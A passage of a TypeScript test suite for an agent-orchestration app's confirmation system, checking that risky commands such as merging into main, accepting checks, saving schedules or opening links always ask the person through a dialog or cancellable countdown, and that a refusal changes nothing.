  const refused = (message: string) => ({ ok: false, error: { code: 'forbidden', message: `${message} ${DIALOG_DECLINED}` } });

  it('checks.accept asks once, in the native dialog; a no is refused and accepts nothing', async () => {
    const yes = ask();
    expect((await yes.invoke('checks.accept', accept)).ok).toBe(true);
    expect(yes.log).toEqual([`dialog: ${CHECKS}`, 'accepted']);
    expect(yes.said).toEqual(["Accept a project's checks"]);
    expect(yes.waiting()).toBe(0);

    const no = ask({ answers: { [CHECKS]: false } });
    expect(await no.invoke('checks.accept', accept)).toEqual(refused('The checks were not accepted.'));
    expect(no.log).toEqual([`dialog: ${CHECKS}`]);
    expect(no.waiting()).toBe(0);
  });

  it('a list that is not the one shown opens no dialog, so it keeps the countdown', async () => {
    const t = ask();
    expect(await t.invoke('checks.accept', { ...accept, hash: '0'.repeat(64) })).toMatchObject({ ok: false, error: { code: 'conflict' } });
    expect(t.log).toEqual(['countdown']);
  });

  it('Merge into main asks once the first time; a repeat, which opens no dialog, gets the countdown', async () => {
    const t = ask({ accepted: true });
    expect((await t.update(mergeMain)).ok).toBe(true);
    expect(t.log.splice(0)).toEqual([`dialog: ${MERGE}`]);
    expect(t.mode()).toBe('merge_main');
    expect((await t.update(landing({ mode: { p1: 'manual' } }))).ok).toBe(true);
    expect(t.log.splice(0)).toEqual(['countdown']);
    expect((await t.update(mergeMain)).ok).toBe(true);
    expect(t.log).toEqual(['countdown']);
    expect(t.mode()).toBe('merge_main');
  });

  it('with the checks not accepted yet, their own question still follows, also after a repeat; a no to it is no refusal', async () => {
    const t = ask({ answers: { [CHECKS]: false } });
    expect(await t.update(mergeMain)).toMatchObject({ ok: true, value: { say: expect.stringMatching(/^Nothing lands yet in demo/) } });
    expect(t.log.splice(0)).toEqual([`dialog: ${MERGE}`, `dialog: ${CHECKS}`]);
    await t.update(landing({ mode: { p1: 'manual' } }));
    t.log.length = 0;
    expect((await t.update(mergeMain)).ok).toBe(true);
    expect(t.log).toEqual(['countdown', `dialog: ${CHECKS}`]);
    expect(t.mode()).toBe('merge_main');
  });

  it('a no to Merge into main is refused, and nothing is saved', async () => {
    const t = ask({ answers: { [MERGE]: false } });
    expect(await t.update(mergeMain)).toEqual(refused('How work lands was not changed.'));
    expect(t.log).toEqual([`dialog: ${MERGE}`]);
    expect(t.mode()).toBe('manual');
  });

  const model = (over: Record<string, unknown> = {}) => ({ id: 'm1', name: 'Local', provider: 'local', baseUrl: 'http://localhost:1234', model: 'x', extraEnv: {}, ...over });
  it.each<[string, unknown, number]>([
    ['Merge into main and push', landing({ mode: { p1: 'merge_main' }, localMerge: { p1: { push: true } } }), 1],
    ['a value beside it that is already set', { ...mergeMain, ui: { accent: '#7AA2F7' } }, 1],
    ['forge auto-merge, also without required checks: both dialogs', landing({ autoMerge: { p1: { on: true, withoutRequiredChecks: true } } }), 2],
    ['a CLI path', { claude: { cliPath: '/opt/claude' } }, 1],
    ['extra flags', { codex: { extraFlags: '--verbose' } }, 1],
    ['a marketplace index', { marketplace: { indexUrl: 'https://example.com/index.json' } }, 1],
    ['a first custom model', { models: { custom: [model()] } }, 1],
  ])('settings.update asks only in its dialogs: %s', async (_name, patch, dialogs) => {
    const t = ask({ accepted: true });
    expect(await t.update(patch)).toMatchObject({ ok: true });
    expect(t.log.filter((l) => l.startsWith('dialog'))).toHaveLength(dialogs);
    expect(t.log).not.toContain('countdown');
  });

  it.each<[string, unknown]>([
    ['another setting', { ...mergeMain, agents: { ...mergeMain.agents, maxRunning: 9 } }],
    ['the merge method', landing({ autoMerge: { p1: { on: true, method: 'rebase' } } })],
    ['another CLI setting', { claude: { cliPath: '/opt/claude', defaultMode: 'plan' } }],
  ])('a settings patch that also changes something its dialog does not name keeps the countdown: %s', async (_name, patch) => {
    const t = ask({ accepted: true, countdown: 'cancel' });
    const before = t.db.settings.get();
    expect(await t.update(patch)).toMatchObject({ ok: false, error: { code: 'cancelled' } });
    expect(t.log).toEqual(['countdown']);
    expect(t.db.settings.get()).toEqual(before);
  });

  it('a custom model list that drops or renames a model the dialog does not show keeps the countdown', async () => {
    const t = ask({ countdown: 'cancel' });
    t.db.settings.update({ models: { custom: [model(), model({ id: 'm2' })] as never } });
    for (const custom of [[model({ baseUrl: 'http://localhost:9' })], [model({ baseUrl: 'http://localhost:9' }), model({ id: 'm2', name: 'Other' })]]) {
      await t.update({ models: { custom } });
      expect(t.log.splice(0)).toEqual(['countdown']);
    }
  });

  it.each<[CommandName, unknown, string, string]>([
    ['checks.save', { projectId: 'p1', checks: LIST }, 'saved', 'The checks were not accepted.'],
    ['agents.deletePermanently', { agentId: 'agt-1' }, 'deleted', ''],
    ['shell.openLink', { url: 'https://example.com/page' }, 'opened', ''],
    ['settings.saveCustomModel', { model: model() }, '', 'The custom model was not changed.'],
    ['settings.saveProjectSetup', { projectId: 'p1', setup: 'pnpm install' }, '', 'The setup command was not saved.'],
  ])('%s asks once, in its dialog, and a no is refused', async (command, input, effect, message) => {
    const yes = ask();
    expect(await yes.invoke(command, input)).toMatchObject({ ok: true });
    expect(yes.log).toEqual([expect.stringMatching(/^dialog: /), ...(effect ? [effect] : [])]);
    const no = ask({ answers: { [yes.seen[0]!.title]: false } });
    expect(await no.invoke(command, input)).toEqual({ ok: false, error: { code: 'forbidden', message: `${message} ${DIALOG_DECLINED}`.trim() } });
    expect(no.log).toEqual([yes.log[0]]);
  });

  it.each<[CommandName, unknown]>([
    ['checks.save', { projectId: 'p1', checks: LIST }],
    ['agents.deletePermanently', { agentId: 'nobody' }],
    ['shell.openLink', { url: 'https://github.com/oide/oide' }],
    ['settings.saveProjectSetup', { projectId: 'p1', setup: null }],
  ])('%s keeps the countdown when it would open no dialog', async (command, input) => {
    const t = ask({ accepted: true, countdown: 'cancel' });
    expect(await t.invoke(command, input)).toMatchObject({ ok: false, error: { code: 'cancelled' } });
    expect(t.log).toEqual(['countdown']);
  });

  it('with no window to show the dialog, the countdown decides: refused', async () => {
    const t = ask({ window: false });
    expect(await t.invoke('checks.accept', accept)).toMatchObject({ ok: false, error: { code: 'denied-no-ui' } });
    expect(t.log).toEqual([]);
  });

  it('with Bypass all permissions on, the dialog still asks', async () => {
    const t = ask({ bypass: true, accepted: true });
    expect((await t.update(mergeMain)).ok).toBe(true);
    expect(t.log).toEqual([`dialog: ${MERGE}`]);
  });

  describe('what made the dialog certain changes before the command runs', () => {
    const schedule = (goal: string, over: Record<string, unknown> = {}) => ({
      spec: { projectId: 'p1', title: goal, goal, mode: 'auto', strategy: { kind: 'single', lead: { model: 'sonnet' } } },
      rule: { kind: 'daily', time: '02:00' },
      enabled: true,
      ...over,
    });
    /** The person's answers, given one by one while the dialogs are open. */
    function held() {
      const open: Array<(ok: boolean) => void> = [];
      const t = ask({ answer: () => new Promise<boolean>((r) => void open.push(r)) });
      const answer = async (n: number, ok: boolean) => {
        await vi.waitFor(() => expect(open).toHaveLength(n));
        // Time for the other call to be decided and wait in the queue behind this dialog.
        await new Promise((r) => setTimeout(r, 20));
        open[n - 1]!(ok);
      };
      return { ...t, answer };
    }

    it('two schedules saved at once: the second asks too, after the yes to the first', async () => {
      const t = held();
      const a = t.invoke('schedules.save', schedule('A'));
      const b = t.invoke('schedules.save', schedule('B'));
      await t.answer(1, true);
      await t.answer(2, false);
      expect(await a).toMatchObject({ ok: true });
      expect(await b).toEqual(refused('The schedule was not switched on.'));
      expect(t.log).toEqual(['dialog: Switch on A?', 'dialog: Switch on B?']);
      expect(t.schedules.list().map((x) => x.spec.goal)).toEqual(['A']);
      // Confirmed on this machine now, and nothing waits: the countdown asks.
      await t.invoke('schedules.save', schedule('C'));
      expect(t.log.slice(2)).toEqual(['countdown']);
    });

    it("the first dialog is the person's own, from the window: a schedule switched on meanwhile still asks", async () => {
      const t = held();
      const off = await t.schedules.save(schedule('B', { enabled: false }) as never);
      setConfirmOverride(async () => {
        t.log.push('window');
        setConfirmOverride(() => {
          t.log.push('dialog');
          return false;
        });
        await new Promise((r) => setTimeout(r, 20));
        return true;
      });
      const a = t.schedules.save(schedule('A') as never);
      const b = t.invoke('schedules.setEnabled', { id: off.id, enabled: true });
      expect((await a).enabled).toBe(true);
      expect(await b).toMatchObject({ ok: false, error: { code: 'forbidden' } });
      expect(t.log).toEqual(['window', 'dialog']);
      expect(t.schedules.list().find((x) => x.id === off.id)?.enabled).toBe(false);
    });

    it('an edit of a schedule switched on meanwhile still asks', async () => {
      const t = held();
      const off = await t.schedules.save(schedule('A', { enabled: false }) as never);
      const a = t.invoke('schedules.setEnabled', { id: off.id, enabled: true });
      const b = t.invoke('schedules.save', { ...schedule('Other work'), id: off.id });
      await t.answer(1, true);
      await t.answer(2, false);
      expect(await a).toMatchObject({ ok: true });
      expect(await b).toMatchObject({ ok: false });
      expect(t.schedules.list()[0]?.spec.goal).toBe('A');
    });

    it('checks accepted meanwhile: saving them still asks', async () => {
      const t = ask({ meanwhile: (s) => void s.checks.accept('p1', checksHash(LIST)) });
      expect((await t.invoke('checks.save', { projectId: 'p1', checks: LIST })).ok).toBe(true);
      expect(t.log).toEqual(['accepted', `dialog: ${CHECKS}`, 'saved']);
    });

    it('a settings patch its dialogs no longer tell is refused, and nothing is saved', async () => {
      const t = ask({ meanwhile: (s) => void s.pickedCli.add(pathKey(resolve('/opt/claude'))) });
      expect(await t.update({ claude: { cliPath: '/opt/claude' } })).toMatchObject({ ok: false, error: { code: 'conflict' } });
      expect(t.log).toEqual([]);
      expect(t.db.settings.get().claude.cliPath).not.toBe('/opt/claude');
    });

    it('a custom model beside another one is saved after its dialog', async () => {
      const t = ask();
      t.db.settings.update({ models: { custom: [model({ id: 'm2' })] as never } });
      expect(await t.invoke('settings.saveCustomModel', { model: model() })).toMatchObject({ ok: true });
      expect(t.log).toEqual([expect.stringMatching(/^dialog: /)]);
    });
  });

  it('a call cancelled before its dialog opened runs nothing', async () => {
    const t = ask();
    expect(await t.invoke('checks.accept', accept, AbortSignal.abort())).toMatchObject({ ok: false, error: { code: 'aborted' } });
    expect(t.log).toEqual([]);
  });
});

/** The least input a command's schema takes, from its JSON Schema. */
type Json = Record<string, unknown> & { properties?: Record<string, Json>; required?: string[]; items?: Json; anyOf?: Json[]; oneOf?: Json[]; enum?: unknown[] };
function sample(s: Json): unknown {
  if ('const' in s) return s.const;
  if (s.enum) return s.enum[0];
  const one = s.anyOf ?? s.oneOf;
  if (one) return sample(one[0]!);
  switch (s.type) {
    case 'object':
      return Object.fromEntries((s.required ?? []).map((k) => [k, sample(s.properties![k]!)]));
    case 'array':
      return Array.from({ length: Number(s.minItems ?? 0) }, () => sample(s.items ?? {}));
    case 'string':
      return 'x'.repeat(Number(s.minLength ?? 1));
    case 'integer':
    case 'number':
      return Math.max(1, Number(s.minimum ?? 1));
    case 'boolean':
      return true;
    default:
      return null;
  }
}

describe('oide_invoke: every entry of CONFIRM_COMMANDS asks', () => {
  const HASH = 'a'.repeat(64);
  /** What the least input lacks: a field with a pattern, or the part that makes the call risky. */
  const EXTRA: Partial<Record<CommandName, Record<string, unknown>>> = {
    'accounts.remove': { id: 'acc-second' },
    'agents.setMode': { mode: 'bypassPermissions' },
    'agents.spawn': { mode: 'bypassPermissions' },
    'artifacts.boardApply': { ops: [{ op: 'delete_card', cardId: 'c1' }] },
    'artifacts.boardApprove': { seen: HASH },
    'artifacts.writeFiles': { deletes: ['old.html'] },
    'checks.accept': { hash: HASH },
    'custom.save': { server: { id: 's1', name: 's', route: 'command', transport: { kind: 'stdio', command: 'npx', args: [] }, savedTo: 'my-settings' } },
    'extensions.addFromGit': { url: 'https://example.com/ext.git' },
    'files.replace': { files: [{ root: 'x', path: 'x', hash: HASH, matches: [{ line: 1, column: 1, length: 1, text: 'x' }] }] },
    'git.pullDiverged': { push: true },
    'landing.revert': { mergeId: 'merge-0001' },
    'schedules.save': { rule: { kind: 'daily', time: '02:00' }, enabled: true },
    'settings.saveTechnique': { projectId: 'p1' },
    'shell.openLink': { url: 'https://example.com/page' },
  };
  const risky = Object.keys(CONFIRM_COMMANDS) as CommandName[];
  /** The ones that open their dialog whatever the state of the app (the confirmation-coverage test finds each dialog). */
  const ALWAYS: CommandName[] = ['custom.probeCommand', 'extensions.addFromGit', 'shell.openLink'];

  const run = async (command: CommandName, opens: (command: CommandName, input: unknown) => Promise<boolean>) => {
    const schema = z.toJSONSchema(Commands[command].input, { io: 'input', unrepresentable: 'any' }) as Json;
    const input = { ...(sample(schema) as object), ...EXTRA[command] };
    const parsed = Commands[command].input.safeParse(input);
    expect(parsed.error?.issues, command).toBeUndefined();
    expect(confirmationFor(command, parsed.data), command).toBeTruthy();
    const calls: string[] = [];
    const svc = new OrchestratorCommandsService({
      isOrchestrator: () => true,
      turnFromPerson: () => true,
      dispatch: async () => (calls.push('ran'), { ok: true, value: {} }),
      confirm: async () => (calls.push('countdown'), 'cancelled'),
      opensOwnDialog: opens,
    });
    const r = await svc.invoke(ORCH, { command, input, full: true });
    return { calls, r };
  };

  it.each(risky)('%s: a countdown, unless its own dialog is certain; never neither', async (command) => {
    // No dialog: the countdown, and its cancel runs nothing.
    const none = await run(command, async () => false);
    expect(none.calls).toEqual(['countdown']);
    expect(none.r).toMatchObject({ ok: false, error: { code: 'cancelled' } });
    // What decides it cannot tell (nothing it looks at answers): the countdown again.
    const unknown = new Proxy({}, { get: () => { throw new Error('not known'); } }) as Services;
    const unsure = await run(command, (c, i) => opensOwnDialog(unknown, c, i));
    expect(unsure.calls).toEqual(ALWAYS.includes(command) ? ['ran'] : ['countdown']);
    // Only a listed command may ever skip it.
    if (!Object.hasOwn(OWN_DIALOGS, command)) expect(await opensOwnDialog({} as Services, command, {})).toBe(false);
  });
});
